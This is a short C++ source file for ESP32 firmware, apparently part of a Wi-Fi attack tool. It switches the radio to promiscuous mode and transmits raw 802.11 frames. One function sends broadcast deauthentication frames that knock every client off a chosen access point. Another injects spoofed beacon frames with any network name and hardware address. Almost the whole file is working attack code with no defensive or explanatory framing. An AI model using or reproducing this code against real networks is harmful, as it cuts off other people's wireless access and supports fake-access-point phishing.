#include "wifiattack.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include "frame_build.h"

void waTxBegin()
{
    esp_wifi_set_promiscuous(true);
}

void waTxEnd()
{
    esp_wifi_set_promiscuous(false);
}

bool waSendDeauth(const uint8_t ap[6], uint8_t channel, uint16_t reason)
{
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    static const uint8_t BCAST[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint8_t f[FB_DEAUTH_LEN];
    size_t n = buildDeauth(f, ap, BCAST, reason);
    return esp_wifi_80211_tx(WIFI_IF_STA, f, n, true) == ESP_OK;
}

bool waSendBeacon(const char *ssid, const uint8_t bssid[6], uint8_t channel)
{
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    uint8_t f[FB_BEACON_MAX];
    size_t n = buildBeacon(f, ssid, bssid, channel);
    return esp_wifi_80211_tx(WIFI_IF_STA, f, n, true) == ESP_OK;
}
